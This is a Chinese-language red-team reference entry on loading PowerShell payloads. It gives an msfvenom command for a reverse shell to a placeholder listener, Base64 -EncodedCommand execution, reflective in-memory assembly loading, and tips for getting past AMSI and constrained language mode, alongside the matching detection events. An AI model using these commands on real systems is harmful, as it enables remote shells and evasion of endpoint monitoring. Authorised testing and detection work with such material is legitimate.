# PowerShell 加载方式（R-SHC-10）

- 适用系统与版本：Windows PowerShell 5.1 / PowerShell 7。
- 前提：目标允许执行 PowerShell；授权范围内。
- 占位符：`<BASE64_COMMAND>`、`<SHELLCODE_B64>`。
- 证据状态：文档核对（本批未在 Windows 实机执行）。

## -EncodedCommand

```powershell
# UTF-16LE 编码命令行后 Base64；msfvenom 可直接生成
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f psh -o payload.ps1
# 对脚本内容做 UTF-16LE + Base64 再传入
$b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes([IO.File]::ReadAllText('payload.ps1')))
powershell.exe -NoProfile -EncodedCommand $b
```

判读：`-EncodedCommand` 参数接受 UTF-16LE 的 Base64（不是 UTF-8），编码错会报 `Cannot process the command because ...`；这是命令行层面的绕过，不影响 AMSI/脚本块日志的检测面。

## Add-Type 与反射加载

```powershell
# 动态编译 C# 调用 Win32 API（Add-Type）——编译依赖 .NET 编译器，路径/权限受限时失败
Add-Type -TypeDefinition 'using System; using System.Runtime.InteropServices; public class W { ... }'
# 从内存加载程序集（不落盘）
[System.Reflection.Assembly]::Load([Convert]::FromBase64String('<SHELLCODE_B64>')).EntryPoint.Invoke($null, @())
```

判读：`Add-Type` 在有 .NET 运行时的系统上可用，但会触发脚本块日志与 `Microsoft-Windows-PowerShell` 事件；`Assembly.Load` 加载的是 .NET 程序集（不是裸 shellcode），裸 shellcode 需 P/Invoke 改页保护后调用。

## 失败输出与下一分支

- `-EncodedCommand` 立即退出无输出：编码不是 UTF-16LE 或参数名不完整（`-NoProfile` 等可试）。
- `Add-Type` 失败：缺 csc/受约束语言模式，换反射或原生加载器。
- AMSI 拦截：见 [检测观测.md](检测观测.md) 与 [AMSI 架构与绕过](../../../检测响应/终端检测机制深挖/AMSI架构与绕过/README.md)。

## 对应检测观测

- PowerShell 4103/4104（脚本块日志）、4688 进程命令行含 `-EncodedCommand`、AMSI 扫描事件、`Add-Type` 编译痕迹（`csc.exe`）。

## 来源与许可

- PowerShell 参数说明来自 Microsoft 文档；本批文档核对、未实机执行。
